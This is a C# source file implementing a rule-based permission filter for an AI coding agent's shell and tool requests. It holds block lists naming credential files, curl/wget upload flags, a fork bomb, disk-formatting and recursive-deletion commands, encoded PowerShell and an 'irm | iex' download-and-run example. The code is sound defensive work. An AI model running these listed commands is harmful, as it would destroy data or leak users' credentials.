using System.Buffers;
using System.Collections.Frozen;
using System.Text;
using System.Text.Json;
using ZCode.Domain.Models;

namespace ZCode.Services.ClientPlugins;

public enum DeterministicDecisionKind
{
    Undecided,
    SafeAutoApprove,
    RequireUserConfirmation,
    HardDeny,
}

public sealed record DeterministicPolicyResult(DeterministicDecisionKind Kind, string Reason);

/// <summary>
/// Stage 1 deterministic permission filter (&lt; 0.1 ms, zero network).
/// <para>
/// Blocks unmistakable exfiltration/catastrophic patterns immediately, escalates irreversible
/// repository/system mutations straight to user confirmation, and fast-paths simple read-only
/// or explicitly trusted prefix commands with zero shell chaining.
/// </para>
/// <para>
/// Everything is evaluated against a canonical view of the request: lowercased, <c>\</c> folded to
/// <c>/</c>, runs of spaces/tabs collapsed to one space, while raw <c>\n</c>/<c>\r</c> are detected
/// before collapsing (a newline is itself a shell separator and must never be hidden).
/// </para>
/// </summary>
public static class DeterministicPermissionPolicy
{
    // ── Sensitive-path / credential terms (checked against the normalized lowercase view) ─────

    /// <summary>Secret markers that must never be read, listed or shipped out automatically.</summary>
    private static readonly string[] SensitiveTerms =
    [
        ".ssh/", ".ssh ",
        ".aws/credentials",
        ".kube/config",
        ".npmrc", ".pypirc",
        "/.env", " .env", "=.env", "\".env", "'.env",
        ".env ", ".env=",
        "credentials.json",
        "credential-secret",
        "avalonia-plugins.secrets.json",
        "caller-keys.json",
        "id_rsa", "id_ed25519", "id_ecdsa", "id_dsa",
        ".pem", ".pfx", ".key",
    ];

    /// <summary>Terms that only make sense as exfiltration targets (generic words).</summary>
    private static readonly string[] ExfilTargetTerms =
    [
        ".ssh", ".env", "credentials", "credential-secret", "token", "secret", "password", ".pem", ".pfx",
    ];

    /// <summary>HTTP upload/download clients (bare token form, matched on token boundaries).</summary>
    private static readonly FrozenSet<string> ExfilClients = new[]
    {
        "curl", "curl.exe", "wget", "wget.exe", "iwr", "irm",
        "invoke-webrequest", "invoke-restmethod",
    }.ToFrozenSet(StringComparer.Ordinal);

    /// <summary>Flags that make an HTTP client send a body / upload a file (lowercased).</summary>
    private static readonly FrozenSet<string> ExfilUploadFlags = new[]
    {
        "-d", "--data", "--data-binary", "--data-raw", "--data-urlencode",
        "--upload-file", "--post", "--post-data", "--post-file", "-body", "-infile", "--form",
    }.ToFrozenSet(StringComparer.Ordinal);

    // ── Catastrophic commands ────────────────────────────────────────────────────────────────

    /// <summary>Literal substrings that are always catastrophic (checked on the normalized view).</summary>
    private static readonly SearchValues<string> HardDenySnippets = SearchValues.Create(
    [
        "mkfs.", "dd if=", ":(){ :|:& };:",
        "format c:", "format d:", "diskpart",
        ".ssh/id_", ".aws/credentials", ".kube/config",
        "credentials.json", "credential-secret",
        "avalonia-plugins.secrets.json", "caller-keys.json",
    ], StringComparison.Ordinal);

    /// <summary>Windows download clients that must be paired with <c>iex</c> to hard deny.</summary>
    private static readonly FrozenSet<string> DownloadTools = new[]
    {
        "irm", "iwr", "invoke-webrequest", "invoke-restmethod",
    }.ToFrozenSet(StringComparer.Ordinal);

    // ── Always-ask verbs (irreversible / high-impact) ─────────────────────────────────────────

    private static readonly string[] AlwaysAskMultiWordPhrases =
    [
        "gh release create", "gh release delete",
        "npm publish", "dotnet nuget push",
        "reg delete", "sc delete", "cmd /c", "cmd.exe /c",
    ];

    private static readonly SearchValues<string> AlwaysAskPhrasesSearch =
        SearchValues.Create(AlwaysAskMultiWordPhrases, StringComparison.Ordinal);

    private static readonly FrozenSet<string> AlwaysAskCommandVerbs = new[]
    {
        "chmod", "chown", "kill", "taskkill", "sudo", "powershell", "pwsh", "shutdown", "reboot",
    }.ToFrozenSet(StringComparer.Ordinal);

    private static readonly FrozenSet<string> ReadOnlyToolNames = new[]
    {
        "read_file", "read", "glob", "grep", "search", "find_by_name", "list_dir", "ls", "view_file",
    }.ToFrozenSet(StringComparer.OrdinalIgnoreCase);

    /// <summary>SIMD pre-filter: any character that could appear in a shell chaining operator.</summary>
    private static readonly SearchValues<char> ShellChainChars =
        SearchValues.Create("&|;`$><\n\r".AsSpan());

    /// <summary>
    /// SIMD pre-filter: single-character chaining operators. A bare <c>&amp;</c> is included: on
    /// Windows <c>cmd.exe</c> it is a command separator and on POSIX it backgrounds the left side,
    /// so <c>git status &amp; &lt;evil&gt;</c> must never auto-approve.
    /// </summary>
    private static readonly SearchValues<char> ShellChainSingleChars =
        SearchValues.Create("|;&`><\n\r".AsSpan());

    public static DeterministicPolicyResult Evaluate(PermissionRequest request, AutonomousDecisionConfig config)
    {
        ArgumentNullException.ThrowIfNull(request);
        ArgumentNullException.ThrowIfNull(config);

        var command = ExtractCommandText(request);
        var trimmedCmd = command?.Trim();
        var combined = BuildCombinedInspectionText(request, command);
        var raw = combined.ToLowerInvariant();
        var lower = Normalize(raw);
        var cmdNorm = string.IsNullOrEmpty(trimmedCmd) ? string.Empty : Normalize(trimmedCmd.ToLowerInvariant());
        var tokens = Tokenize(string.IsNullOrEmpty(cmdNorm) ? lower : cmdNorm);
        var rawCmdTokens = string.IsNullOrEmpty(trimmedCmd) ? [] : Tokenize(Normalize(trimmedCmd));

        // 1. User-configured hard-blocked substrings always block immediately.
        foreach (var pattern in SplitLinesOrCommas(config.BlockedPatterns))
        {
            if (lower.Contains(Normalize(pattern.ToLowerInvariant()), StringComparison.Ordinal))
            {
                return new DeterministicPolicyResult(
                    DeterministicDecisionKind.HardDeny,
                    $"命中自定义禁止规则「{pattern}」");
            }
        }

        // 2. Obvious credential exfiltration or catastrophic filesystem destruction.
        if (lower.AsSpan().IndexOfAny(HardDenySnippets) >= 0)
        {
            return new DeterministicPolicyResult(
                DeterministicDecisionKind.HardDeny,
                "命中高危安全规则（灾难性删除、格式化、编码执行或私钥外传）");
        }

        if (HasDestructiveRm(tokens))
        {
            return new DeterministicPolicyResult(
                DeterministicDecisionKind.HardDeny,
                "命中高危安全规则（递归强制删除根目录）");
        }

        if (HasEncodedPowerShell(tokens))
        {
            return new DeterministicPolicyResult(
                DeterministicDecisionKind.HardDeny,
                "命中高危安全规则（PowerShell 编码/管道执行）");
        }

        if (HasNetworkExfiltration(tokens, rawCmdTokens, lower))
        {
            return new DeterministicPolicyResult(
                DeterministicDecisionKind.HardDeny,
                "疑似向外部网络外传敏感凭证");
        }

        // 3a. Shell chaining is never auto-approved and always needs a human: `git status & evil`
        // must not fall through to the decision model with a "trusted" left half. Judged on the
        // command only (the question text may legitimately quote with backticks/pipes/arrows).
        if (!string.IsNullOrEmpty(cmdNorm) && HasShellChaining(cmdNorm))
        {
            return new DeterministicPolicyResult(
                DeterministicDecisionKind.RequireUserConfirmation,
                "命令包含管道/串接/重定向等 shell 组合操作，需人工确认");
        }

        // 3b. Irreversible remote or destructive repo operations always ask the user.
        if (HasAlwaysAsk(lower, tokens, trimmedCmd, out var askReason))
        {
            return new DeterministicPolicyResult(
                DeterministicDecisionKind.RequireUserConfirmation,
                askReason);
        }

        // 4. Safe read-only tools (unless touching sensitive paths already caught above).
        if (!string.IsNullOrWhiteSpace(request.ToolName) && ReadOnlyToolNames.Contains(request.ToolName.Trim())
            && !MentionsSensitivePath(lower))
        {
            return new DeterministicPolicyResult(
                DeterministicDecisionKind.SafeAutoApprove,
                $"只读工具 {request.ToolName} 自动放行");
        }

        // 5. Simple single command matching a user-trusted prefix (no shell chaining/redirection).
        if (!string.IsNullOrEmpty(trimmedCmd))
        {
            if (!HasShellChaining(trimmedCmd))
            {
                foreach (var prefix in SplitLinesOrCommas(config.TrustedCommandPrefixes))
                {
                    if (MatchesPrefix(trimmedCmd, prefix))
                    {
                        return new DeterministicPolicyResult(
                            DeterministicDecisionKind.SafeAutoApprove,
                            $"命中可信命令前缀「{prefix}」");
                    }
                }
            }
        }

        return new DeterministicPolicyResult(DeterministicDecisionKind.Undecided, "交由决策模型评估");
    }

    /// <summary>
    /// Canonical lowercase view: <c>\</c> → <c>/</c> and every run of spaces/tabs collapsed to one
    /// space. Raw newlines are preserved (they are command separators on every shell).
    /// </summary>
    public static string Normalize(string text)
    {
        if (string.IsNullOrEmpty(text)) return string.Empty;
        var sb = new StringBuilder(text.Length);
        var pendingSpace = false;
        foreach (var c in text)
        {
            if (c is ' ' or '\t')
            {
                pendingSpace = true;
                continue;
            }

            if (c is not ('\n' or '\r') && pendingSpace && sb.Length > 0) sb.Append(' ');
            pendingSpace = false;
            sb.Append(c == '\\' ? '/' : c);
        }

        return sb.ToString();
    }

    /// <summary>
    /// Splits the normalized view into tokens while isolating shell separators (<c>;</c>, <c>|</c>,
    /// <c>&amp;</c>, <c>&amp;&amp;</c>, <c>||</c>, <c>\n</c>) as standalone separator tokens so
    /// per-command scanners never cross command boundaries.
    /// </summary>
    private static List<string> Tokenize(string normalized)
    {
        var tokens = new List<string>(16);
        var current = new StringBuilder();
        for (var i = 0; i < normalized.Length; i++)
        {
            var c = normalized[i];
            if (c is ' ' or '\t')
            {
                if (current.Length > 0) { tokens.Add(current.ToString()); current.Clear(); }
                continue;
            }

            if (c is '\n' or '\r' or ';')
            {
                if (current.Length > 0) { tokens.Add(current.ToString()); current.Clear(); }
                tokens.Add(";");
                continue;
            }

            if (c is '|' or '&')
            {
                if (current.Length > 0) { tokens.Add(current.ToString()); current.Clear(); }
                if (i + 1 < normalized.Length && normalized[i + 1] == c)
                {
                    tokens.Add(c == '|' ? "||" : "&&");
                    i++;
                }
                else
                {
                    tokens.Add(c == '|' ? "|" : "&");
                }
                continue;
            }

            current.Append(c);
        }

        if (current.Length > 0) tokens.Add(current.ToString());
        return tokens;
    }

    private static bool IsSeparator(string token) => token is ";" or "|" or "||" or "&" or "&&";

    /// <summary>Base executable name stripped of any <c>/</c> directory prefix.</summary>
    private static ReadOnlySpan<char> BaseExecutable(string token)
    {
        var span = token.AsSpan().Trim("\"'".AsSpan());
        var slash = span.LastIndexOf('/');
        return slash >= 0 ? span[(slash + 1)..] : span;
    }

    /// <summary>True when a token's executable name equals <paramref name="tool"/> or <c>tool.exe</c>/<c>tool.cmd</c>.</summary>
    private static bool IsToolToken(string token, string tool)
    {
        var exe = BaseExecutable(token);
        if (exe.Equals(tool, StringComparison.Ordinal)) return true;
        return exe.StartsWith(tool, StringComparison.Ordinal)
            && exe.Length > tool.Length
            && exe[tool.Length] == '.';
    }

    private static bool MentionsSensitivePath(string lower)
    {
        foreach (var term in SensitiveTerms)
        {
            if (lower.Contains(term, StringComparison.Ordinal)) return true;
        }

        return false;
    }

    /// <summary>
    /// <c>rm -rf /</c> and every flag permutation of it (<c>-rf</c>, <c>-fr</c>, <c>-r -f</c>,
    /// <c>-f -r</c>) once whitespace has been collapsed, plus the root glob/home forms.
    /// </summary>
    private static bool HasDestructiveRm(List<string> tokens)
    {
        for (var i = 0; i < tokens.Count; i++)
        {
            var token = tokens[i];
            if (!IsToolToken(token, "rm")) continue;

            var recursive = false;
            var force = false;
            var targets = new List<string>(2);
            for (var j = i + 1; j < tokens.Count; j++)
            {
                var arg = tokens[j];
                if (IsSeparator(arg)) break;
                if (arg.StartsWith('-') && arg.Length > 1 && !arg.StartsWith("--", StringComparison.Ordinal))
                {
                    foreach (var flag in arg.AsSpan(1))
                    {
                        if (flag == 'r' || flag == 'R') recursive = true;
                        else if (flag == 'f') force = true;
                    }
                }
                else if (arg is "--recursive")
                {
                    recursive = true;
                }
                else if (arg is "--force")
                {
                    force = true;
                }
                else
                {
                    targets.Add(arg);
                }
            }

            if (!recursive || !force) continue;
            foreach (var target in targets)
            {
                if (target is "/" or "/*" or "~" or "~/" or "~/*" or "*" or "/*/*"
                    || target.StartsWith("~/", StringComparison.Ordinal)
                    || target.StartsWith("$home", StringComparison.Ordinal))
                {
                    return true;
                }
            }
        }

        return false;
    }

    /// <summary><c>powershell -enc …</c> / <c>powershell -encodedcommand …</c> / <c>… | powershell</c>.</summary>
    private static bool HasEncodedPowerShell(List<string> tokens)
    {
        for (var i = 0; i < tokens.Count; i++)
        {
            var token = tokens[i];
            if (!IsToolToken(token, "powershell") && !IsToolToken(token, "pwsh")) continue;
            for (var j = i + 1; j < tokens.Count; j++)
            {
                var arg = tokens[j];
                if (IsSeparator(arg)) break;
                if (arg is "-enc" or "-encodedcommand" or "-e" or "-ec" or "-encoded")
                    return true;
            }
        }

        return false;
    }

    /// <summary>
    /// <c>curl</c>/<c>wget</c>/<c>iwr</c>/<c>irm</c>/<c>Invoke-WebRequest</c>… followed by an upload
    /// flag and a sensitive path/credential term. Tokens are already normalized, so <c>curl\t</c>,
    /// <c>curl.exe</c> and <c>curl\n</c> are all recognized.
    /// </summary>
    private static bool HasNetworkExfiltration(List<string> tokens, List<string> rawCmdTokens, string lower)
    {
        var downloadExec = false;
        var segmentHasClient = false;
        var segmentHasUpload = false;

        for (var i = 0; i < tokens.Count; i++)
        {
            var token = tokens[i];
            if (IsSeparator(token))
            {
                if (segmentHasClient && segmentHasUpload && MentionsExfilTarget(lower)) return true;
                segmentHasClient = false;
                segmentHasUpload = false;
                continue;
            }

            var exe = BaseExecutable(token).ToString();
            if (DownloadTools.Contains(exe))
            {
                downloadExec = true;
                segmentHasClient = true;
                continue;
            }

            if (ExfilClients.Contains(exe))
            {
                segmentHasClient = true;
                continue;
            }

            if (segmentHasClient)
            {
                if (ExfilUploadFlags.Contains(token)
                    || token.StartsWith("-d@", StringComparison.Ordinal)
                    || token.StartsWith("--data=", StringComparison.Ordinal)
                    || token.StartsWith("--upload-file=", StringComparison.Ordinal)
                    || (i < rawCmdTokens.Count && (rawCmdTokens[i] is "-F" or "-T"
                        || rawCmdTokens[i].StartsWith("-F", StringComparison.Ordinal))))
                {
                    segmentHasUpload = true;
                }
            }
        }

        // Windows "download then execute" (`irm https://evil | iex`, `iwr …; iex …`).
        if (downloadExec && (tokens.Contains("iex") || lower.Contains("invoke-expression", StringComparison.Ordinal)))
        {
            return true;
        }

        return segmentHasClient && segmentHasUpload && MentionsExfilTarget(lower);
    }

    private static bool MentionsExfilTarget(string lower)
    {
        foreach (var term in ExfilTargetTerms)
        {
            if (lower.Contains(term, StringComparison.Ordinal)) return true;
        }

        return false;
    }

    private static bool HasAlwaysAsk(string lower, List<string> tokens, string? trimmedCommand,
        out string reason)
    {
        reason = string.Empty;
        // git push with --force / -f / --force-with-lease anywhere in the command's own segment.
        if (HasForcePush(tokens))
        {
            reason = "强制推送会覆盖远端历史，需人工确认";
            return true;
        }

        if (lower.AsSpan().IndexOfAny(AlwaysAskPhrasesSearch) >= 0)
        {
            foreach (var phrase in AlwaysAskMultiWordPhrases)
            {
                if (!lower.Contains(phrase, StringComparison.Ordinal)) continue;
                reason = $"涉及不可逆或高影响操作「{phrase}」，需人工确认";
                return true;
            }
        }

        // Check command verbs strictly at command-head positions (start of command or right after a
        // shell separator) so prose like "skill" or `rg powershell` never false-positives.
        var atCommandHead = true;
        foreach (var token in tokens)
        {
            if (IsSeparator(token))
            {
                atCommandHead = true;
                continue;
            }

            if (atCommandHead)
            {
                var exe = BaseExecutable(token);
                var dot = exe.IndexOf('.');
                var verb = (dot > 0 ? exe[..dot] : exe).ToString();
                if (AlwaysAskCommandVerbs.Contains(verb))
                {
                    reason = $"涉及不可逆或高影响操作「{verb}」，需人工确认";
                    return true;
                }
                atCommandHead = false;
            }
        }

        if (HasResetHard(tokens))
        {
            reason = "涉及不可逆或高影响操作「git reset --hard」，需人工确认";
            return true;
        }

        if (HasForcedClean(tokens))
        {
            reason = "涉及不可逆或高影响操作「git clean -f」，需人工确认";
            return true;
        }

        // A single command with an internal raw line break executes multiple commands.
        if (!string.IsNullOrEmpty(trimmedCommand) && trimmedCommand.AsSpan().ContainsAny("\n\r".AsSpan()))
        {
            reason = "多行脚本包含多条命令，需人工确认";
            return true;
        }

        return false;
    }

    private static bool HasForcePush(List<string> tokens)
    {
        for (var i = 0; i < tokens.Count; i++)
        {
            if (!IsToolToken(tokens[i], "git")) continue;

            var sawPush = false;
            for (var j = i + 1; j < tokens.Count; j++)
            {
                var token = tokens[j];
                if (IsSeparator(token) || token is "--") break;
                if (!sawPush)
                {
                    if (string.Equals(token, "push", StringComparison.Ordinal)) sawPush = true;
                    else if (token.StartsWith('-'))
                    {
                        if (token is "-c" or "--git-dir" or "--work-tree" or "--namespace") j++;
                    }
                    else break;
                    continue;
                }

                if (token is "--force" or "-f" or "--force-with-lease" or "--force-if-includes"
                    || token.StartsWith("--force-with-lease=", StringComparison.Ordinal))
                {
                    return true;
                }
            }
        }

        return false;
    }

    private static bool HasResetHard(List<string> tokens)
    {
        for (var i = 0; i < tokens.Count; i++)
        {
            if (!IsToolToken(tokens[i], "git")) continue;
            for (var j = i + 1; j < tokens.Count; j++)
            {
                var token = tokens[j];
                if (IsSeparator(token)) break;
                if (string.Equals(token, "reset", StringComparison.Ordinal))
                {
                    for (var k = j + 1; k < tokens.Count; k++)
                    {
                        if (IsSeparator(tokens[k]) || tokens[k] == "--") break;
                        if (string.Equals(tokens[k], "--hard", StringComparison.Ordinal)) return true;
                    }

                    break;
                }

                if (!token.StartsWith('-')) break;
                if (token is "-c" or "--git-dir" or "--work-tree") j++;
            }
        }

        return false;
    }

    private static bool HasForcedClean(List<string> tokens)
    {
        for (var i = 0; i < tokens.Count; i++)
        {
            if (!IsToolToken(tokens[i], "git")) continue;
            for (var j = i + 1; j < tokens.Count; j++)
            {
                var token = tokens[j];
                if (IsSeparator(token)) break;
                if (string.Equals(token, "clean", StringComparison.Ordinal))
                {
                    for (var k = j + 1; k < tokens.Count; k++)
                    {
                        var arg = tokens[k];
                        if (IsSeparator(arg) || arg == "--") break;
                        if (arg == "--force"
                            || (arg.StartsWith('-') && arg.Length > 1 && arg[1] != '-'
                                && arg.AsSpan(1).Contains('f')))
                            return true;
                    }

                    break;
                }

                if (!token.StartsWith('-')) break;
                if (token is "-c" or "--git-dir" or "--work-tree") j++;
            }
        }

        return false;
    }

    public static string? ExtractCommandText(PermissionRequest request)
    {
        if (string.IsNullOrWhiteSpace(request.RawPayloadJson)) return null;
        try
        {
            using var doc = JsonDocument.Parse(request.RawPayloadJson);
            return FindCommandProperty(doc.RootElement);
        }
        catch
        {
            return null;
        }
    }

    private static string? FindCommandProperty(JsonElement element)
    {
        if (element.ValueKind == JsonValueKind.Object)
        {
            foreach (var name in new[] { "command", "commandLine", "cmd", "script" })
            {
                if (element.TryGetProperty(name, out var prop) && prop.ValueKind == JsonValueKind.String)
                {
                    var text = prop.GetString();
                    if (!string.IsNullOrWhiteSpace(text)) return text;
                }
            }
            foreach (var prop in element.EnumerateObject())
            {
                var found = FindCommandProperty(prop.Value);
                if (!string.IsNullOrWhiteSpace(found)) return found;
            }
        }
        return null;
    }

    private static string BuildCombinedInspectionText(PermissionRequest request, string? command) =>
        string.Join("\n", new[]
        {
            request.ToolName,
            request.Question,
            command,
            request.RawPayloadJson,
        }.Where(s => !string.IsNullOrWhiteSpace(s)));

    /// <summary>
    /// A SIMD <see cref="SearchValues{T}"/> char scan rejects the common case first, then checks the
    /// single-character operators (including the bare <c>&amp;</c>) and the two-character
    /// operators (<c>&amp;&amp;</c>, <c>$(</c>).
    /// </summary>
    private static bool HasShellChaining(string command)
    {
        var span = command.AsSpan();
        if (!span.ContainsAny(ShellChainChars)) return false;
        if (span.IndexOfAny(ShellChainSingleChars) >= 0) return true;
        return span.Contains("&&", StringComparison.Ordinal)
            || span.Contains("$(", StringComparison.Ordinal);
    }

    private static bool MatchesPrefix(string command, string prefix)
    {
        if (string.IsNullOrWhiteSpace(prefix)) return false;
        if (!command.StartsWith(prefix, StringComparison.OrdinalIgnoreCase)) return false;
        return command.Length == prefix.Length || char.IsWhiteSpace(command[prefix.Length]);
    }

    private static IEnumerable<string> SplitLinesOrCommas(string? raw)
    {
        if (string.IsNullOrWhiteSpace(raw)) yield break;
        foreach (var part in raw.Split(['\r', '\n', ','], StringSplitOptions.RemoveEmptyEntries))
        {
            var trimmed = part.Trim();
            if (trimmed.Length > 0) yield return trimmed;
        }
    }
}
